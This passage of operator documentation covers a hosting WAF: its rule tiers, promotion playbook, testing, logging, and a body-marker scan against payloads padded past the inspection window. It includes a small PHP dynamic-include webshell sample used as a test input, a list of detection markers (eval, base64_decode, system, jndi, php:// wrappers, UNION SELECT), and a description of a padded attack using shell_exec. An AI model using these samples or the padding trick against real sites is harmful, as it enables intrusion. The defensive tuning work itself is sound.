# CFM WAF and Challenge-Clearance Boundary

The in-path Lua WAF: what it checks, how to run and tune it, why its rules are
shaped the way they are. The rule list and each rule's default mode live in
code, not here: the ids in `internal/webdetector/waf_rule_ids.go` (Go registry, mirrored
by `RULE_IDS` in `configs/lua/cfm_waf.lua`, parity enforced by tests), the modes in
`configs/cfm-waf.rules` ("Promoting a rule"). Read them with `cfm webtop waf rules` or
`GET /api/v1/waf/rules`. Autoblock of block-tier hits: `docs/waf-autoblock-design.md`.
CVE rules (10000+): `WAF_CVE.md`.

---

## Security principle

- **Challenge** is a bot/human gate. A solved `cfm_clearance` proves the client passed the gate.
- **WAF** is payload inspection. A clearance does **not** prove the request payload is safe.
- They complement each other. Clearance must skip repeated challenge gates; it must **never** skip exploit detection or block decisions.

Threat surface (shared hosting): outdated WordPress/Joomla/Drupal, vulnerable plugins, public upload handlers, admin AJAX/REST/XML-RPC, file managers, plugin/theme editors, backup/migration plugins, hijacked admin sessions. WAF inspection must continue post-clearance because authenticated attackers and stolen browser sessions are in scope.

---

## Severity model

Every WAF rule produces an action:

```
disabled (0) < logonly (1) < challenge (2) < challenge_v2 (3) < challenge_click (4) < block (5)
```

`_M.check` collects every match into a `hits` array and returns the strongest action. A `block` hit short-circuits later detectors (block is the cap; a `challenge_v2` hit does **not** short-circuit). Rule order no longer affects enforcement.

### The `challenge_click` mode

`challenge_v2`, and the solve must also **click the page's button**, whatever input it
reports: the first solve is asked (403, `result=v2_confirm confirm=arm v2_confirm_arm=waf`),
and its re-post passes only with the click. The same as cfm-web's "Challenge + click", asked
by a WAF rule (`confirmArm`, `challenge_v2.go`). For a rule that people hit too, but rarely,
and where a script should have more to do than wait: between `challenge_v2` and `block`.

- **Set it** as `"mode": "challenge_click"` (or by tag in `modes`) in `configs/cfm-waf.rules`,
  with `engine_min` 17, or per node as `rule_<name> = "challenge_click"`.
- The mark is per IP and lives 15 minutes, like the v2 mark beside it: in that time **every**
  challenge the IP solves asks for the click, on any site of the node. A verified good bot is
  not spared, as under any mark.
- A client with a clearance is not asked again: as at `challenge_v2`, its hit is logged, or a
  block in the high-risk families.
- It never bans. No rule ships at it. Where a rule has a cap of its own it stays: 501 is
  `auth_burst_direct_mode` (`challenge_v2`) at most for a direct client.

### The `challenge_v2` tier

A challenge-tier mode with teeth at verify time. The edge serves the **same**
challenge page as `challenge`; the `ip_push` carries the verbatim
`challenge_v2`, and the daemon records a **per-IP** rung mark (15 min,
`challengeV2MarkTTL`). A solve from that IP is scored for passive headless
evidence (`challenge_v2.go` D5), and a failing score earns **no clearance**
(`result=v2_reject`, retry-able). **Real-input rescue:** a failing solve with
pointer input, no certain tell (webdriver / headless UA) and a score of at
most 100, not counting linux_sw's / mac_sw's share (so at most 120 for a
desktop Linux or Mac solve) nor os_lie's, passes as `result=solved` with `v2_rescued=input`; a higher score is
never rescued.

The mark is per IP because the pushed decision is: cfm.lua serves the
challenge on every web host the IP visits. For its 15 minutes it withholds the
good-bot waiver on every web host of the IP and arms every web solve from it,
also one answering a challenge the WAF did not impose (`v2=mark` beside
`src=vhost:…` is expected). It is read for **web-scope** verifies only: a
panel-port solve releases nothing, a passing web solve releases the IP on
every host. The scope comes from `X-CFM-Panel-Port` / `X-Forwarded-Port`,
stamped by the panel listeners and cleared by the web `/__cfm_verify`
locations (`TestVerifyLocations_*`).

- **Set or revert per rule** in `/etc/cfm/cfm_waf_config.lua`, then reload the
  edge (see "Promoting a rule"): `rule_<name> = "challenge_v2"`,
  or `"challenge"` to step one rule back. The whole challenge tier ships at
  `challenge_v2`: a v1 challenge is a paper wall to a JS-capable bot, and v2
  costs a real human nothing (absence never convicts). That includes 102
  (bypass-list crawlers never reach the WAF; FP case 1: narrow the rule, do
  not move it back down) and 201 (score ≥ 99 still hard-blocks). Watch
  `detection_history type=challenge_v2_reject` for a rule that rejects
  legitimate solvers.
- **Wire and autoblock.** The bridge decision stays plain `challenge`.
  `waf_security` feeds on `action=block` only, so this tier never bans. One
  push per IP and family per minute (`should_push`) covers every web host.
- **Reading the logs.** `cfm.waf.log` has `"action":"challenge_v2"`; the solve
  in the challenges log (`cfm.challenges.json.log`) has `"hs":<score>` and `"v2":"mark"`. One grain is named,
  by precedence `fp` > `geo` > `vhost` > `mark`, so the same solve can read
  `v2=vhost` / `v2=fp` / `v2=geo` with identical teeth. `hs=0` is a **pass**
  (no tell fired), not "humanity proved".
- **`v2=` absent after a `challenge_v2` hit — check in this order.** First
  `CHALLENGE_V2_PASSIVE`: with the rung off there is no `hs=` either, and
  nothing else is wrong. With `hs=` present the mark is missing: a panel-scope
  verify (`:2083`/`:2087`/`:2096`, by design); a solve after the 15 min TTL; or
  the mark store hit its cap and failed open, silent except for one
  `[challenge_v2] per-IP WAF mark store full` daemon log line per episode. It
  happens in storms: grep for it before blaming the push.
- **Kill switches** (`[webdetector]`): `CHALLENGE_V2_PASSIVE=0` (the edge then
  behaves as plain `challenge`), `CHALLENGE_V2_INPUT_RESCUE=0`.
- Post-clearance conversion treats it as `challenge`; TTL is the challenge
  TTL. The panel-port gate (`cfm_panel.lua`) enforces block only, so a
  `challenge_v2` rule is observe-only on `:2083/:2087/:2096`.
- **Version skew.** A CFM older than 2026-09-22 maps `challenge_v2` to
  `disabled`: setting it before upgrading **silently turns the rule off**. New
  Lua with an old daemon (mid-upgrade) challenges but leaves no mark or log.
  Upgrade first, then set the tier.


Return shape: `(hit, reason, ttl, action, hits, waf_rule_id)`. The first four are the original API; `hits` is per-rule diagnostics; `waf_rule_id` is the strongest rule's stable numeric ID (see [Rule IDs](#rule-ids) below).

---

## Operating the WAF

This section is for the operator running the WAF in production. After landing
a new detector or after a stretch of production traffic, the question is
always: are these rules catching real attacks without flagging legit users?
The hit-rate aggregator is what makes that question answerable with data,
not eyeballing.

### Reviewing hit-rates

Run weekly. The window matters — a week of traffic gives a stable rate even
on low-volume vhosts.

```bash
cfm webtop waf hit-rates --hours 168                  # last 7 days, all hosts
cfm webtop waf hit-rates --hours 168 --host site.com  # one vhost
cfm webtop waf hit-rates --hours 168 --hint ok_to_promote  # only candidates
cfm webtop waf hit-rates --json                       # machine-readable
```

Output is one row per registered rule with a `promotion_hint` column. Read
the hint, look up the rule, decide what to do:

| Hint | Condition | Operator action |
|---|---|---|
| `ok_to_promote` | hits > 0 AND rate < 0.01% | Safe to promote one mode level. |
| `silent` | inspected > 0 AND hits == 0 | Verify the rule isn't broken before promoting. Run a known-positive sample (see "Testing a rule fires" below). If it fires, leave at logonly and wait. If not, debug. |
| `review` | 0.01% ≤ rate < 1% | Investigate FP candidates in `cfm.waf.log` before promoting. Tighten the rule or add per-vhost exclusions for noisy hosts. |
| `noisy` | rate ≥ 1% | Clear FP source. Either tighten the detector or add per-vhost exclusions. Don't promote. |
| `n_a` | inspected == 0 | Insufficient data — wait for the flusher (~1 minute) or for traffic. |

### Promoting a rule

There is no CLI to change a rule's mode. It stands in one place, the rule's own entry in
`configs/cfm-waf.rules`:

```json
{"id": 702, "name": "rule_c2_tunnel", "mode": "challenge_v2",
 "modes": {"RENTRY": "block"}, "hold": true, …}
```

- `mode`: `disabled`, `logonly`, `challenge_v2` or `block`.
- `modes`: the mode of a hit by its tag, where
  one part of a rule is ready and another is not. A tag at or under the rule's `mode` is a
  cap: it stays there on a node that raises the rule. One above it follows a node that
  lowers the rule.
  A tag is what stands behind the family in the reason (`WAF_C2:TUNNEL:RENTRY`). Limits
  that are not by tag stay in `cfm_waf.lua`: 201 from a score of 99 and on a secret's path
  (block), 404 for a logged-in visitor of wp-admin (its challenge), 333 (never above 329), 416 in a multipart body (`php_file_body_multipart_mode`),
  418's fields and calls, 438 on admin-ajax / admin-post, 501 for a direct client
  (`auth_burst_direct_mode`), 510's `HIDDEN_METHOD`, 607, 10011's burn-in tags, 10028 off
  the cart routes, 10036's `_HOOK` tags, 10042 for a logged-in visitor, 10045's `TOKEN`.
- `hold`: a block is a 403 without a ban (`RULE_<id> = 1` in `[waf_security]` arms it on a
  node). Its hit is recorded behind every armed block.

After a change: `make waf-modes`, which writes the two files that the edge's Lua
(`cfm_waf_modes.lua`) and the daemon (`waf_modes_gen.go`) read, then a look at their diff.
CI fails when they are not what the rules file says. cfm-edge needs engine 16 to read these
fields; on an older one every rule stays the Lua's.

On one node, the operator file `/etc/cfm/cfm_waf_config.lua` overrides it:

```lua
-- /etc/cfm/cfm_waf_config.lua
return {
  rule_persistence = "challenge",   -- disabled | logonly | challenge | challenge_v2 | block
}
```

The daemon copies it within ~5 s to `/var/lib/cfm/lua/cfm_waf_config.lua`
(`root:cfm 0640`, first line a "generated by cfm" header,
`internal/wafconfig`), because the edge workers run as `cfm` and cannot read
root-only `/etc/cfm`. The daemon log says `[wafconfig] … copied … reload the
edge to apply it`; the workers load the file once, so **reload the edge**.
Deleting the `/etc/cfm` file removes the copy (reload again). Never edit the
copy: the next sync replaces it. A file placed in `/var/lib/cfm/lua/` by hand
(no header) is moved aside as `cfm_waf_config.lua.handplaced.<time>` the first
time `/etc/cfm/cfm_waf_config.lua` appears. A file that fails to load (a
syntax error, no `return`, not a table) is not applied and logs
`[cfm_waf] cfm_waf_config.lua ignored, WAF overrides NOT applied: …` in the
edge error log.

(Until 2026-11-18 nothing read `/etc/cfm/cfm_waf_config.lua`, although the
docs and release notes pointed there; no node had one.)

Changing a mode for the fleet is a change of the rules file, as above.

**The playbook (don't skip steps):**

1. Land each new detector with mode `logonly`.
2. Wait at least one full week of production traffic.
3. Promote `logonly → challenge_v2` only if `promotion_hint == ok_to_promote`.
4. Wait at least one more week with no operator complaints.
5. Promote to `block` only if no operator complaints AND
   `promotion_hint == ok_to_promote`. A block promotion can arm the family's
   autoblock: decide that in the same change (CLAUDE.md §6).
6. Never go `logonly → block` directly (outside the exception below).
7. To switch a rule off on one node: `rule_<name> = "disabled"` in the file
   above.

**Exception: a CVE under active exploitation (a 0-day, an emergency).** The
playbook is for heuristics. A detector keyed on a named vulnerability's own
exploit marker (taken from a public PoC, the vendor patch or captured attack
traffic, never from memory: `WAF_CVE.md`) may ship straight at `block` (a 403)
or `challenge`, when a week of logonly would leave sites open to a live
exploit. The nft ban is decided apart from the edge action: an exact marker
may arm it; a leg that matches a shape or a size instead of the marker (a cut
body, a field legitimate traffic also sends) ships with the ban held per rule
(`HoldAutoblock`, `RULE_<id> = 0`), so a false positive costs one refused
request, not a banned visitor, or ships at `challenge` / `logonly`. Write the
evidence and the tier in the rule's CFG comment and its `WAF_CVE.md` row, and
read its hits after the first days as for any promotion. Examples: 10036,
10037, 10041 (block, ban held), 10011 (markers, armed) with 10042 (its
OVERSIZE size leg, ban held).

False positives become tuning data: adjust score, context, or family — don't
just disable the rule. Most of the time the right move is a per-vhost
exclusion (see [Per-vhost rule exclusions](#per-vhost-rule-exclusions))
rather than disabling globally.

### Testing a rule fires (offline)

Before promoting, verify the rule actually catches its attack class. The
quickest path is a one-off `luajit` invocation that loads the WAF module
and feeds it a hand-crafted body:

```bash
luajit -e '
package.path = "configs/lua/?.lua;" .. package.path
_G.ngx = {
  now=function() return 1 end,
  decode_base64=function() return nil end,
  log=function() end,
  ERR=0, WARN=1, INFO=2,
}
local waf = require("cfm_waf")

-- Disable everything, then enable just the rule under test
local snap = waf.get_config()
for k in pairs(snap) do if k:sub(1,5)=="rule_" then waf.set_rule(k,"disabled") end end
waf.set_rule("rule_php_webshell_body", "challenge")

-- Feed a sample body and print the verdict
local hit, reason, _ttl, action, _hits, rule_id = waf.check({
  uri="/x.php", args="", method="POST", ip="1.2.3.4",
  headers={["Content-Type"]="application/x-www-form-urlencoded"},
  body=[[<?php $tmp=$_POST["k"]; include $tmp;]],
})
print(string.format("hit=%s reason=%s action=%s rule_id=%s",
  tostring(hit), tostring(reason), tostring(action), tostring(rule_id)))
'
```

Output:

```
hit=true reason=WAF_PHP_WEBSHELL_BODY:RAW_DYN_INCLUDE action=block rule_id=404
```

This is exactly what `cfm.lua` would see at access-phase time. Useful for:

- **`silent` rules** — confirm the detector is wired up and reachable.
- **`review`/`noisy` rules** — feed real samples from `cfm.waf.log` to
  see what triggers them.
- **New detectors** — sanity-check before pushing to production.

### Testing the WAF from your own address (`WAF_TEST_IPS`)

The offline check above runs `cfm_waf.lua` alone. To test a rule with real
requests through a node's edge (its real config, HTTP/2, chunked bodies,
cfm-edge's body facts), list the address you test from in that node's
`[webdetector] WAF_TEST_IPS` (exact addresses, at most 8; applies within
~15 s, no reload). For that address:

- the WAF runs as for anyone, and its 403s stand;
- every response the WAF checked carries `X-CFM-WAF`: the matched rules as
  `<id>:<action>`, the headline first (`401:block,402:block`), or `none`.
  No header means the WAF did not run for that request (a path or method it
  skips, an error, or an edge whose Lua predates the key);
- nothing stays behind. The bridge keeps no per-IP decision for it (its
  answer is the `IGNORE_IPS` one, so the block one sample earned cannot
  refuse the next), and records no history row, no autoblock event and no
  403 observation. The log-driven engine ingests none of its requests
  either: a run of attack samples counts toward no 403 / 404 / malpath
  threshold and no vhost-wide signal. Each hit is logged to `cfm.waf.log` with `"test":true`,
  without the per-(IP, family, tier) cooldown.

The bridge's answer for it is the `IGNORE_IPS` one for the whole decision,
not only the per-IP part. A test address also passes the edge ban, the
proxied-client IP filter, client policies, traffic rules and vhost (lockdown
included) challenges, on the panel ports too. An edge that cached an allow for
it keeps that answer up to `EDGE_OK_IP_TTL` after you remove the address.
What the edge does after the WAF still runs. ClamAV still scans its uploads,
so an EICAR or webshell sample still raises the infected-upload notification,
and inline mode refuses it (`clam_block`). `X-CFM-WAF` shows what the rules
matched; what was enforced can differ, for example a challenge converted to
logonly for a client holding a clearance. Test with POSTs or uncached paths
when the host is behind Cloudflare: a cache rule that ignores
`Cache-Control` could store the header with the page.

It is not `IGNORE_IPS`: the edge exempts an ignored address from everything,
the WAF included (`cfm.lua` Step 0a). It whitelists nothing else either. Other
detectors can still ban the address (ModSecurity at the origin, for one), so put
it in an nft allow as well (`cfm allow`, or the dyndns list). On an Imunify360
node, add it to Imunify's whitelist too:

```bash
imunify360-agent ip-list local add --purpose white <ip> --comment "cfm WAF test"
```

Imunify graylists an address whose requests trip its own WAF at the origin.
Its graylist then drops the address's port 443 in the filter table *after*
CFM's DNAT. The node stops answering that address altogether, even though
CFM's NAT rule runs first. This happened on virgo on 2026-12-17, during the
first test run.

Remove the address when the test is done.

### Investigating FPs in `cfm.waf.log`

Every WAF trigger writes one JSON object per line to `cfm.waf.log`, with
all fields needed for FP investigation: UA, Referer, Content-Type, ASN,
country, action, TTL, and the rule id.

```bash
# Hits for a specific rule
grep '"waf_rule_id":410' /var/log/cfm/cfm.waf.log | jq

# Hits with a specific reason family
grep '"reason":"WAF_DYN_INCLUDE' /var/log/cfm/cfm.waf.log | jq

# Last 24h of hits on a specific vhost
grep '"host":"example.com"' /var/log/cfm/cfm.waf.log | jq
```

### Body coverage measurement (`[cfm_body_facts]`, log only)

The rules see at most the first `waf_body_max_len` bytes of a body (32 KB),
and the read gate leaves some bodies unread. Three reasons, the outcomes
below:
- an uninspectable Content-Type (`skip_ct`);
- no Content-Length where the location streams (`skip_nocl`);
- more than `waf_body_read_max_cl` (1 MB) where the location streams
  (`skip_big`): every PUT / PATCH, and a POST off the read allowlist. `cfm_body_facts.lua` measures how
often that happens and what `check()` costs. It decides nothing. It answers
whether inspecting more of the body (a whole-body pass in Lua, or C in
cfm-edge) is worth building, and for which traffic.

Every 10 minutes the edge error log gets two WARN lines per node, written
30 seconds after the window closes. Each worker counts in its own memory, and
a per-worker timer adds the counts to the shared dict every 10 seconds, so a
request takes no shared-dict lock and a quiet node still writes its windows:

```
[cfm_body_facts] kind=bodies v=2 window=600 start=<unix> cand=<n> <outcome>=<size>:<n>,… spool=<n> burnin=<n>
[cfm_body_facts] kind=timing v=2 window=600 start=<unix> clock=mono nb=n:…,sum_us:…,max_us:…,<bucket>:<n>,… sm=… cut=…
```

- `cand`: requests that carry a body (Content-Length > 0, or a POST / PUT /
  PATCH without one), counted in the log phase whatever ran for them.
- Outcomes, each split by size: `le32k`, `le256k`, `le1m`, `le8m`, `le64m`,
  `gt64m`, `nocl` (unread, no Content-Length).
  - `nowaf_<why>`: the request never reached the WAF's body decision. The
    log phase tells why (`cfm_body_facts.nowaf_reason`), from a mark that
    cfm.lua and cfm_panel.lua each set in `ngx.ctx` (`cfm_bf_ran`),
    `$cfm_bypass_ip`, `$upstream_addr` and `$cfm_pass`, in this order:
    - `nowaf_panel`: a panel port (cfm_panel.lua ran). It reads no body by
      design: cpsrvd authenticates, and the panel WAF checks headers and
      URI only.
    - `nowaf_nolua`: a location that runs neither handler (the challenge
      endpoints, a panel port's rsync / dsync transfer tunnel, any location
      with its own `access_by_lua`), and a request nginx itself refused
      before the access phase (the server-level `limit_req` / `limit_conn`,
      a panel port's `error_page 497` for plain HTTP). A bypass-listed
      client there counts here too.
    - `nowaf_bypass`: cfm.lua ran and the client is on the crawler (`1`) or
      CDN (`2`) bypass list, a crawler held by a vhost lockdown included
      (it skips the WAF too).
    - `nowaf_answered`: cfm.lua ran and the edge answered itself: no
      upstream, and `$cfm_pass` empty (an edge ban, a fingerprint deny, a
      UA rule's 444 / 429). Not a gap: the body never reached an origin.
      (Every challenge comes after the WAF, so a challenged body is counted
      by the WAF's own outcome.)
    - `nowaf_exempt`: cfm.lua ran and passed the request to the origin
      without the WAF (an exemption step: `/.well-known/`, the panel proxy
      subdomains' API, …), or a fail_open error before the WAF sent it to
      the origin. The one to read when it is large. An upload to
      such a step that the client dropped mid-body counts here too: nginx
      had not reached the origin yet (no upstream; it logs 400 on HTTP/1.1,
      499 on HTTP/2), but `$cfm_pass` names it.

    `v=1` lines (before the split) carry a single `nowaf`. In the one
    window that spans the upgrade's reload, an old worker still draining
    can flush `nowaf` counts that the `v=2` line does not print, so the
    outcomes add up to less than `cand` there.

    An internal redirect after cfm.lua (an `error_page`, such as
    cfm-admin's on an upstream 5xx, or the micro-cache `ngx.exec`) loses
    `ngx.ctx`: a body the WAF already counted is then counted a second time,
    as `nowaf_nolua`.
  - `wafoff`: the whole WAF is excluded for the host / path, or is off on
    the node (or did not load).
  - `full`: read, the rules saw all of it.
  - `cut`: read, the rules saw only the first 32 KB. **This is the gap.**
  - `empty`: read, nothing in it.
  - `err`: the read failed.
  - `skip_ct` / `skip_nocl` / `skip_big`: not read, for the gate's reason
    (`cfm_waf_util.waf_body_gate_reason`, the gate's own truth table).
  - `skip_method`: a body on a method the WAF never reads.
  - `skip_other`: cfm_waf_util did not load.
- `spool`: read bodies nginx had written to a temp file (over
  `client_body_buffer_size`, 1 MB). `burnin`: bodies read only because the
  location buffers them (named after the time when their hits only logged).
- `kind=timing`: the time of `waf.check()` alone, on the monotonic clock, in microseconds. Unlike `luams=`,
  it does not include the client's upload. Three classes:
  - `nb`: no body inspected;
  - `sm`: a body seen whole;
  - `cut`.

  Each has its count, sum, max and a histogram (`lt100us` … `ge100ms`).
  `clock=none` means the clock did not load, and the classes are then empty.

Up to 40 `kind=sample` lines per node per window, at most one per outcome
and host, name the host, port, method, path, media type, Content-Length,
the length read, the bytes the rules saw and, from the log phase, the
response status (`st=`). Only bodies over 32 KB or of unknown size are
sampled, and only for `cut`, `err`, `wafoff`, the `skip_*` outcomes and the
`nowaf_*` ones but `nowaf_answered`. `nowaf_exempt` and `nowaf_nolua` are
sampled at any size, because there the question is which step or location:
up to 10 more lines a window, under a cap of their own, one per outcome and
path rather than per host (every challenge solve is a small POST to
`/__cfm_verify` on its own host).

**Where a cut body's check spends its time** (`kind=prof`). While the
check of a `cut` body runs, every function of
`cfm_waf_detectors` and `cfm_waf_util` is swapped for a timed wrapper, and
swapped back right after (the log phase swaps back a check that raised).
No other request pays anything, and no rule code changed for it. Only the
outermost call is timed: a detector that calls another through the module
table counts once, under its own name, with the inner call's time included.
`rest_us` is the time in no wrapped function: cfm_waf's inline rules and the
util helpers it binds as locals at load (`normalize`, `cap`, `scan_str`,
`lower`, `strip_data_uri`, `header_string` and two upload checks), which
therefore never appear by name; a util helper a detector uses counts in that
detector's time. It also holds time in other modules a rule calls
(`cfm_shdict`, …) and the wrappers' clock reads. A call that raised is not
counted, nor are the calls after it in that pass, so a check where a rule
raised has an inflated `rest_us` (no line marks it). The wrappers add a
clock read per call, so a profiled `waf_us` reads slightly high.

```text
[cfm_body_facts] kind=prof v=1 window=600 start=<unix> n=<bodies> total_us=<sum of waf_us> rest_us=<sum> top=det.<fn>:<us>:<calls>,…
[cfm_body_facts] kind=prof_req host=<host> uri=<path> ct=<media type> len=<bytes> waf_us=<us> rest_us=<us> top=det.<fn>:<us>:<calls>,…
```

It is on by default. `body_prof = false` in `/etc/cfm/cfm_waf_config.lua`
turns it off: then no function is wrapped and no `kind=prof` line is written.
Reload the edge to apply it, as for any `cfm_waf_config.lua` change.

The window line lists the 15 functions with the most time over every
profiled body. Up to 10 `kind=prof_req` lines per node per window give one
body each, with its top 6.

```text
# MCP, per node: the summaries, then the samples
edge_error_tail grep="[cfm_body_facts] kind=bodies" lines=200000
edge_error_tail grep="kind=sample o=cut" lines=200000
edge_error_tail grep="kind=sample o=nowaf_exempt" lines=200000
edge_error_tail grep="[cfm_body_facts] kind=prof" lines=200000   # the window lines and the per-body ones
```

**Attack markers past the window** (`kind=markers`, shadow). Padding puts a
payload past the 32 KB the rules read (wp2shell, 2026-11-15: 2.7–3.1 MB of
it; PHP's session decoder skips any padding before `_|O:`), and today only
per-CVE size rules (the `OVERSIZE` legs of 10042, 10028, 10039) answer it.
Every `cut` body is scanned once, right after the edge reads it: its first
1 MB (from memory, or from nginx's temp file for a spooled body) is
lowercased and searched with plain `string.find` for a short list of
high-signal markers, in the forms PHP and the apps decode:

- PHP tags, raw, %-encoded and JSON `\u`-escaped;
- PHP calls a shell or dropper uses (`eval(`, `base64_decode`, `system(`,
  `file_put_contents`, …);
- a serialized object (`O:<n>:"`, `C:<n>:"`) and a session object (`_|O:`);
- `${jndi` (raw and %-encoded);
- the `gopher://`, `phar://`, `php://` and `expect://` wrappers;
- `UNION SELECT` (three spellings) and `information_schema`;
- well-known webshell names;
- in multipart only, a file part whose stored name (the basename of
  `filename=`, double-quoted, single-quoted or bare, close to how PHP reads
  it) has a PHP-executable extension (`fn_php`) or starts with `sess_` (`fn_sess`).

Each marker is recorded as `head` when it lies inside the first 32 KB (what
the rules see) and as `past` at the offset of its first occurrence that does
not. One straddling the boundary counts as past. Nothing decides on it. The
`past` counts are the padding question: how often, where, and which markers.
The `head` counts are what a later speed gate (skip a detector whose markers
are absent) would need. In the harness (Xeon 2.3 GHz) the scan costs, per
MB: 1–5 ms for binary data, about 12 ms for text or base64, and up to about
25 ms for a body built against it (one byte repeated, the first byte of many
needles: `pppp…`, `uuuu…`). It grows linearly with the body; `us_sum` /
`us_max` and the histogram `t=` measure it on the node. Three bounds keep a
body built against the scan from costing more:

- a verified needle (`o:`, `c:`) gives up after 4096 hits that fail the
  check (`cap_v`);
- the 257th `filename=` is not looked at (`cap_fn`). A filename value ends
  at its quote or the line end, and only its last 255 bytes are read, with
  byte loops (no pattern on the client's value). File part names are
  scanned first, outside the time budget, so a loaded node never skips
  them on a big upload;
- the needle loop stops between markers once the scan has run 30 ms
  (`over`): a safety net for a slow or loaded node, since nothing found in
  the harness reaches it.

Either way the body still counts, with what was found until then. It also
costs memory: a lowercase copy of up to 1 MB per cut body, plus the 1 MB
read from the temp file for a spooled one (page cache in practice). Only
cut bodies pay any of it.

```text
[cfm_body_facts] kind=markers v=1 window=600 start=<unix> n=<bodies> bytes=<scanned> trunc=<over 1 MB> cap_v=<n> cap_fn=<n> over=<n> us_sum=<us> us_max=<us> t=<us buckets> past_bodies=<n> past=<marker>:<bodies>,… head=<marker>:<bodies>,…
[cfm_body_facts] kind=marker_req host=<host> uri=<path> ct=<media type> len=<bytes> scanned=<bytes> trunc=0|1 cap_v=0|1 cap_fn=0|1 over=0|1 past=<marker>@<offset>,… head=<marker>,…|-
```

Up to 20 `kind=marker_req` lines per node per window name a body with a
marker past the window. It is on by default; `body_markers = false` in
`/etc/cfm/cfm_waf_config.lua` turns it off (reload the edge). Markers past
1 MB, and bodies the edge streams unread (`skip_*`), are not scanned: those
are C's case (a body filter in cfm-edge), not this pass's.

```text
edge_error_tail grep="[cfm_body_facts] kind=marker" lines=200000   # the window lines and the per-body ones
```

**First reading (2026-12-14, 8 edge nodes, the scan's first ~24 h, read
from the rotated error logs over SSH: `zcat -f /var/log/cfm-edge/error.log*
| grep -a`; the binary bytes in the log need `-a`).** ~4 100 cut bodies
scanned (the scan's first day; the six-day `kind=bodies` count in
`docs/ROADMAP.md` §9f, ~6 000 a day, is a different window and is not
reconciled with it), 25 with a marker past 32 KB (titan 22, rigel 2, orion 1):

- **1 attack.** rigel, a WordPress theme-editor save (`admin-ajax.php`,
  urlencoded, 220 KB, referer `theme-editor.php?file=404.php`) from a
  hijacked admin session: `php_tag_pct` in the head, `move_uploaded_file`,
  `shell_exec` and `base64_decode` past the window. The edge answered 200;
  nothing on disk changed (being investigated apart).
- **24 legitimate uploads.** Plugin / theme `.zip` uploads
  (`update.php?action=upload-plugin`: `php_tag` inside the archive) and
  media uploads (`async-upload.php`: `php_echo`, i.e. `<?=`, three bytes
  that turn up by chance in binary data).
- **Cost:** under 1 ms per body as a rule, 31 ms at most (virgo, six
  `over`); ~60 bodies over 1 MB were scanned only up to 1 MB (`trunc`).

What it says: the padding question is real (an attack past the window, on
day one), and a marker without context is noise in uploads. The part's
content decides what to do with it: binary or an archive (magic bytes) is
ClamAV's (`docs/clamav.md`), text is scanned; `<?=` alone means nothing in
binary data.

**What a cut body is made of** (`kind=parts`, shadow, a reading for the body
scanner in `docs/ROADMAP.md` §9f, Order step 0). The same pass, on the same scanned bytes,
reads what the body carries, so the scanner's design rests on what arrives
rather than on guesses. A multipart body: each part's kind (`F` a file part,
`f` a field), field name, file extension, declared Content-Type, the class of
its first 512 bytes (`zip`, `gzip`, `pdf`, `jpeg`, `png`, `webp`,
`heif_mp4`, `exe`, `elf`, `php`, `svg`, `html`, `text`, `bin`, `empty`, …:
`cfm_body_facts.MAGIC_NAMES`), its size (`+` when the scan ended inside it),
`~mm` when its extension (first) or declared type names a binary class
(image, archive, pdf, media) its bytes are not, and the past-window markers
that fall inside it (`!`; each marker's first occurrence past the window, as
`kind=markers` records it). An urlencoded body: the field count, the three
largest fields and the field each past-window marker sits in. The boundary
comes from the header (`bsrc=hdr`), else the body's first line (`body`),
else `none`; `_nodelim` when the body never uses it. The multipart
filename markers (`fn_php`, `fn_sess`) are not placed in a part. Bounded: 64 parts, 16 header lines /
4 KB a part, 4096 fields; one pass (a real 1 MB body well under a
millisecond, a hostile one up to ~16 ms, so it is skipped for a body
whose marker pass ran `over` its budget). A line keeps under 1.8 KB
whatever its host and path (the parts it names shrink to fit; 6 markers a
part; `more=` / `+more`): nginx cuts a log line at 2 KB.

```
[cfm_body_facts] kind=parts v=1 window=600 start=<unix> mp=<bodies> ue=<bodies> parts=<n> fields=<n> cap=<n> badhdr=<n> open=<n> mm=<n> us_sum=<us> us_max=<us> bsrc=<src>:<n>,… file=<class>:<parts>,… field=<class>:<parts>,… past_in=<class>:<markers>,… past_ue=<markers> err=<n>
[cfm_body_facts] kind=parts_req host=<host> uri=<path> ct=<media type> len=<bytes> scanned=<bytes> trunc=0|1 us=<us> enc=mp bsrc=<src> n=<parts> closed=0|1 cap=0|1 parts=<F|f>:<name>:<.ext|->:<declared ct|->:<class|->:<size>[+][~mm][~badhdr][!<marker>+…[+more]];… [more=<n>]
[cfm_body_facts] kind=parts_req host=… enc=ue n=<fields> cap=0|1 big=<field>:<bytes>,… mk=<marker>@<field>,…[,more]|-
```

Up to 20 `kind=parts_req` lines per node per window, each naming up to 16
parts; no filename, no field value is written, only names, extensions,
declared types and sizes. `err` counts a parts scan that raised (its
marker facts are kept); it should read 0. Nothing reads them: they
answer what to send to ClamAV, what to scan as text, and which field names
carry the large text (`edge_error_tail grep="[cfm_body_facts] kind=parts"`).

The flushed counters live in `cfm_decisions` under `bf|<window>|…` keys
(TTL 30 minutes) and go through `cfm_shdict.incr`; the sample,
`kind=prof_req`, `kind=marker_req` and `kind=parts_req` rate limits are the only shared-dict
work done on a request.
Tests: `scripts/tests/cfm_body_facts_test.lua` (the module),
`cfm_body_facts_prof_test.lua` (the per-function timing),
`cfm_body_facts_markers_test.lua` (the marker scan),
`cfm_body_facts_parts_test.lua` (the parts scan) and
`cfm_body_facts_cfm_test.lua` (cfm.lua's hooks, through the harness).

---

## False-positive case studies

FP shapes seen in production: what the legitimate request looked like, why
the rule tripped, what shipped, and the lesson. This is the **anti-pattern
catalogue for new detectors**: every case passed the tests and the rollout
playbook and was caught only by reading real traffic. Add a case when a new
FP shape changes a rule.

### Catching methodology (what the repeats look like)

1. **Collect a representative window** (a few days, all servers) of raw
   `cfm.waf.log` JSON. The forensic fields (`ua`, `referer`, `ct`,
   `asn_name`, `country`) tell "scraper on a residential proxy" from "real
   user on a Greek ISP". The fleet-history API strips them and truncates per
   agent: fine for dashboards, not for FP hunting.
2. **Aggregate by `(reason, host, ASN, UA family)`.** One (host, ASN) pair
   dominating a rule's hits is a candidate. A residential ISP in the home
   country (Greek ASNs are our litmus) with a modern UA is a stronger one.
3. **Read the URI and Content-Type.** Look for:
    - `data:` URIs or `;base64,` in the path (template artifacts)
    - `/wp-admin/` paths (admin tooling)
    - WordPress REST paths (`/wp-json/…`)
    - `multipart/form-data` (binary file uploads)
    - `application/x-www-form-urlencoded` without `charset=UTF-8` (legacy
      ISO-8859-x / windows-125x form posts)
    - bare-IP `host` headers
4. **Replay the patched detector against the original log.** A short harness
   re-running the rule's Lua over the captured URI + body gives the
   before/after FP count without waiting for a production window (examples in
